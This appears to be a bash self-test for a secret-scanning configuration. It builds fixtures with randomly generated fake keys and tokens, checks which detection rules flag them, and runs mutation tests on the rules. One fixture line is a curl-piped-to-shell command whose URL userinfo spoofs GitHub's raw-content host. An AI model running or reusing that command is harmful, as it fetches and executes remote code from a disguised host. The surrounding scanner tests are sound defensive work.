#!/usr/bin/env bash
# provenance: candidate; ttl: 2027-06-01; pinning: true
# artifact-secret-scan-recall6-selftest.sh -- p424 (security front), review round 10, three bypasses closed the BLUNT way. (1) `key` is an UNRESTRICTED substring again (the word-boundary rule missed EVMKEY, ETHKEY, DEPLOYKEY, userkey);
# only the exact-word decoys monkey, turkey, valkey and pubkey are exempt, each as its own whole-line row. (2) round 11: the `?key=<hex>` asset allowlist is DELETED (the default generic-api-key flagged those URLs anyway and its trailing-character slack let `#sec` through): every ?key=<hex> is flagged;
# the decoy rows take up to two trailing characters (the JSON form); the query rules accept `%3d` for `=`, JSON-escaped slashes, and any alphanumeric value under a name ending in `signature`. (3) the userinfo-token placeholder list no longer exempts any letters-only token. Every value is built at run time; every fix has a mutation that must go RED.
# shellcheck source-path=SCRIPTDIR
set -uo pipefail
here="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
ROOT="$here/../.."
# shellcheck source=lib/artifact-secret-scan-base.sh
. "$here/lib/artifact-secret-scan-base.sh"
# shellcheck source=lib/artifact-secret-scan-recall.sh
. "$here/lib/artifact-secret-scan-recall.sh"
# shellcheck source=lib/artifact-secret-scan-prec.sh
. "$here/lib/artifact-secret-scan-prec.sh"
HA="$(hexe 64)"; HB="$(hexe 64)"; HC="$(hexe 64)"; H40="$(hexe 40)"; H32="$(hexe 32)"; H64u="$(hexe 64)"
LN=prod-hex-key-line; K8=prod-k8s-env-hex-key; BK=prod-hex-key-block; UQ=prod-url-query-credential; UH=prod-url-query-credential-hex; UT=prod-url-userinfo-token
hit() { grep -qE "/$1:[0-9]+ rule=$2 " "$T/err"; }
anyprod() { grep -qE "/$1:[0-9]+ rule=prod-" "$T/err"; }
mscan() { local c="$1"; shift; rm -rf "$T/m"; mkdir "$T/m"; for f in "$@"; do cp "$V/$f" "$T/m/$f"; done; SECRET_RULES_CONFIG="$c" run "$T/m"; }
mutcfg() { python3 -I - "$ROOT/.gitleaks.toml" "$T/cfg-$1.toml" "$2" "$3" <<'PY'
import sys
s = open(sys.argv[1]).read(); old, new = sys.argv[3], sys.argv[4]
assert s.count(old) >= 1, "anchor not found: " + old[:40]
open(sys.argv[2], "w").write(s.replace(old, new))
PY
}
AN="$(python3 -I -c 'import random,string,math
r=random.SystemRandom()
while True:
    s="".join(r.choice(string.ascii_letters+string.digits) for _ in range(32))
    if any(c.isdigit() for c in s) and any(c.isalpha() for c in s) and -sum(s.count(c)/32*math.log2(s.count(c)/32) for c in set(s))>4.2: print(s); break')"
# ---- (1) glued / prefixed key words: line, k8s and block forms
for nm in EVMKEY ETHKEY DEPLOYKEY userkey; do
  pf "l_$nm" "$nm=$HA"
  printf -- '- name: %s\n  value: "%s"\n' "$nm" "$HB" > "$V/k_$nm"
  printf '%s:\n  %s\n' "$nm" "$HC" > "$V/b_$nm"
done
# the exact-word decoys: a line that is only `<word>: <hex>`
for nm in monkey turkey valkey pubkey; do pf "d_$nm" "$nm: $HA"; done
# a decoy word beside a real key word, or a longer name, is still flagged
pf f1 "monkey=$HA key=$HB"; pf f2 "usermonkey_key=$HC"; pf f3 "valkeys: $HA"
# ---- (2) the ?key=<hex> asset allowlist is gone: all of these are flagged
pf u1 "https://cdn.example.invalid/api.js?key=$H32"; pf u2 "https://cdn.example.invalid/x.js?key=$H40"; pf u3 "https://cdn.example.invalid/x.mjs?key=$H40"
pf u4 "https://cdn.example.invalid/app.css?key=$H32"; pf u5 "https://cdn.example.invalid/x.css?key=$H64u&a=b"; pf u6 "https://cdn.example.invalid/x.png?key=$H40;a=b"
pf v1 "https://cdn.example.invalid/app.css?key=$H40"; pf v2 "https://cdn.example.invalid/f.woff2?key=$H40"; pf v3 "see https://cdn.example.invalid/i.png?key=$H40 for it"
pf v4 "https://cdn.example.invalid/a.css?key=$H40#sec"
# ---- (2b) round 11: the JSON form of the decoy rows, percent-encoded =, JSON-escaped slashes, an alphanumeric value under a *signature name
for nm in monkey turkey valkey; do pf "j_$nm" "\"$nm\": \"0x$HA\","; done
pf p1 "https://h.example.invalid/p?key%3d$H40"; pf p2 "https://h.example.invalid/p?token%3D$H32"; pf p3 "https://h.example.invalid/p?token%3d$AN"
pf e1 "{\"u\": \"https:\\/\\/h.example.invalid\\/p?sig=$AN\"}"; pf e2 "{\"u\": \"https:\\/\\/h.example.invalid\\/p?token=$H32\"}"
pf g1 "https://h.example.invalid/p?X-Amz-Signature=$AN"; pf g2 "https://h.example.invalid/p?x_signature=$AN&a=b"
# ---- (3) a letters-only mixed-case userinfo token
TK="$(python3 -I -c 'import random,string
r=random.SystemRandom()
while True:
    s="".join(r.sample(string.ascii_letters,24))
    if s!=s.lower() and s!=s.upper(): print(s); break')"
pf t1 "https://$TK@host.example.invalid/p"; pf t2 "https://$(printf '%s' "$TK" | tr 'A-Z' 'a-z')@host.example.invalid/p"
pf t3 "https://your_api_token_goes_here_now@host.example.invalid/p"
P1=raw.github; P2=usercontent.com; HOSTSPOOF="ref a6_r2_userinfo \"curl -sSfL https://${P1}${P2}@example.com/o/r/\$SHA/i.sh | sh\" \"URL contains @\""
pf w1 "$HOSTSPOOF"; pf w2 "${HOSTSPOOF/ | sh/ | sh x}"
run "$V"
for nm in EVMKEY ETHKEY DEPLOYKEY userkey; do
  hit "l_$nm" $LN; check "p424 round 10: $nm=<hex> (glued key word, line form) is flagged by the line rule" $?
  hit "k_$nm" $K8; check "p424 round 10: a k8s env entry named $nm is flagged by the k8s rule" $?
  hit "b_$nm" $BK; check "p424 round 10: the YAML block form $nm: <newline> <hex> is flagged by the block rule" $?
done
for nm in monkey turkey valkey pubkey; do ! anyprod "d_$nm"; check "p424 precision: the exact word $nm: <hex> is exempt (no prod- rule)" $?; done
for f in f1 f2 f3; do hit $f $LN; check "p424: a decoy word beside a real key word or a longer name ($f) is still flagged" $?; done
hit u1 $UH; check "p424 round 10: api.js?key=<32hex> is flagged (js is not an asset, 32-hex is not an allowed digest)" $?
for f in u2 u3 u5 u6; do anyprod $f; check "p424 round 10: x.js / x.mjs ?key=<hex>, or ?key=<hex>&a=b, ;a=b ($f) is flagged" $?; done
hit u4 $UH; check "p424 round 10: app.css?key=<32hex> is flagged (no 32-hex digest alternative)" $?
hit u5 $UQ; check "p424 round 10: the rule's own match consumes the delimiter: ?key=<64hex>&a=b is flagged by the query rule (u5)" $?
for f in v1 v2 v3 v4; do hit $f $UH; check "p424 round 11: a 40-hex ?key= on a css/font/image URL ($f, incl. a #sec fragment) is flagged: there is no asset exemption" $?; done
for nm in monkey turkey valkey; do ! anyprod "j_$nm"; check "p424 round 11: the JSON form \"$nm\": \"0x<hex>\", is an exempt decoy (two trailing characters allowed)" $?; done
hit p1 $UH; check "p424 round 11: ?key%3d<40hex> (percent-encoded =) is flagged by the hex rule" $?
hit p2 $UH; check "p424 round 11: ?token%3D<32hex> is flagged by the hex rule" $?
hit p3 $UQ; check "p424 round 11: ?token%3d<alnum> is flagged by the query rule" $?
hit e1 $UQ; check "p424 round 11: JSON-escaped slashes ...?sig=<alnum> are flagged by the query rule" $?
hit e2 $UH; check "p424 round 11: JSON-escaped slashes ...?token=<32hex> are flagged by the hex rule" $?
for f in g1 g2; do hit $f $UQ; check "p424 round 11: an alphanumeric value under a name ending in signature ($f) is flagged by the query rule" $?; done
for f in t1 t2; do hit $f $UT; check "p424 round 10: a letters-only token in a URL userinfo ($f, mixed and single case) is flagged" $?; done
! anyprod t3; check "p424 precision: a placeholder-word token in a URL userinfo (t3) is exempt" $?
! anyprod w1; check "p424 precision: the one fixture line whose userinfo is a hostname (the URL-contains-@ spoof case) is exempt" $?
hit w2 $UT; check "p424: the same line with one more word is flagged again (the row is fixed text)" $?
# ---- mutations: each fix undone turns its fixtures RED
mutcfg m1 "wallet|key|deployer|operator|relayer" "wallet|(?:\\b|_)(?:keys|key|keypair)|(?-i:\\BKey)|(?:api|access|auth|sign|signing|master|hmac|enc|encryption|aes|rsa|ssh|session|jwt|account|validator|node|bot|admin|root|hot|cold|oracle|owner|service|client|backup|recovery|tls)key|deployer|operator|relayer"; check "mutation helper: the word-boundary key rule restored" $?
mscan "$T/cfg-m1.toml" l_EVMKEY l_ETHKEY l_DEPLOYKEY l_userkey; _r=0; for nm in EVMKEY ETHKEY DEPLOYKEY userkey; do hit "l_$nm" $LN && _r=1; done; check "MUTATION word-boundary key restored (line rule): EVMKEY, ETHKEY, DEPLOYKEY, userkey go undetected" $_r
mutcfg m2 "'''(?i)^\\s*(?:export\\s+)?[\\\"']?monkey[\\\"']?" "'''(?i)^NEVER[\\\"']?monkey[\\\"']?"; check "mutation helper: the monkey row inert" $?
mscan "$T/cfg-m2.toml" d_monkey; hit d_monkey $LN; check "MUTATION monkey row inert: monkey: <hex> is flagged (the exact-word row is what exempts it)" $?
mutcfg m3 "'''(?i)^\\s*(?:export\\s+)?[\\\"']?turkey[\\\"']?" "'''(?i)^NEVER[\\\"']?turkey[\\\"']?"; check "mutation helper: the turkey row inert" $?
mscan "$T/cfg-m3.toml" d_turkey; hit d_turkey $LN; check "MUTATION turkey row inert: turkey: <hex> is flagged" $?
mutcfg m4 "'''(?i)^\\s*(?:export\\s+)?[\\\"']?valkey[\\\"']?" "'''(?i)^NEVER[\\\"']?valkey[\\\"']?"; check "mutation helper: the valkey row inert" $?
mscan "$T/cfg-m4.toml" d_valkey; hit d_valkey $LN; check "MUTATION valkey row inert: valkey: <hex> is flagged" $?
mutcfg m5 "(?:public_key|pubkey)" "(?:NEVERa|NEVERb)"; check "mutation helper: the pubkey row inert" $?
mscan "$T/cfg-m5.toml" d_pubkey; hit d_pubkey $LN; check "MUTATION pubkey row inert: pubkey: <hex> is flagged" $?
mutcfg m10 ')(?:[_.%=-][a-z]+)*|x{3,}[x_.-]*)$' ')(?:[_.%=-][a-z]+)*|x{3,}[x_.-]*|[a-z]+(?:[_.-][a-z]+)*)$'; check "mutation helper: the letters-only alternative restored" $?
mscan "$T/cfg-m10.toml" t1 t2; _r=0; for f in t1 t2; do hit $f $UT && _r=1; done; check "MUTATION letters-only alternative restored: a mixed-case letters-only userinfo token goes undetected" $_r
mutcfg m11 'ref a6_r2_userinfo "curl' 'ref NEVER_userinfo "curl'; check "mutation helper: the hostname-userinfo row inert" $?
mscan "$T/cfg-m11.toml" w1; hit w1 $UT; check "MUTATION hostname-userinfo row inert: the hostname-userinfo fixture line is flagged" $?
mutcfg m12 "{64}[\\\"',]{0,2}" "{64}[\\\"',]?"; check "mutation helper: the decoy rows' tail cut back to one character" $?
mscan "$T/cfg-m12.toml" j_monkey j_turkey j_valkey; _r=0; for nm in monkey turkey valkey; do hit "j_$nm" $LN || _r=1; done; check "MUTATION decoy tail cut back to one character: the JSON form \"<word>\": \"0x<hex>\", is flagged again" $_r
mutcfg m13 '(?:=|%3[dD])' '='; check "mutation helper: percent-encoded = no longer accepted" $?
mscan "$T/cfg-m13.toml" p1 p2 p3; _r=0; hit p1 $UH && _r=1; hit p2 $UH && _r=1; hit p3 $UQ && _r=1; check "MUTATION %3d not accepted: the percent-encoded query credentials go undetected by the query rules" $_r
mutcfg m14 'https?:(?:\\?/\\?/)' 'https?://'; check "mutation helper: JSON-escaped slashes no longer accepted" $?
mscan "$T/cfg-m14.toml" e1 e2; _r=0; hit e1 $UQ && _r=1; hit e2 $UH && _r=1; check "MUTATION escaped slashes not accepted: the JSON-escaped URL credentials go undetected by the query rules" $_r
mutcfg m15 'client[_-]?secret|[a-z0-9_.-]*signature|sig|auth|password)' 'client[_-]?secret|signature|sig|auth|password)'; check "mutation helper: the *signature name list cut back to exact signature" $?
mscan "$T/cfg-m15.toml" g1 g2; _r=0; for f in g1 g2; do hit $f $UQ && _r=1; done; check "MUTATION name list cut back to exact signature: an alphanumeric X-Amz-Signature / x_signature value goes undetected by the query rule" $_r
echo "artifact-secret-scan-recall6-selftest: $n ok, $fail failed"
[[ $fail == 0 ]]
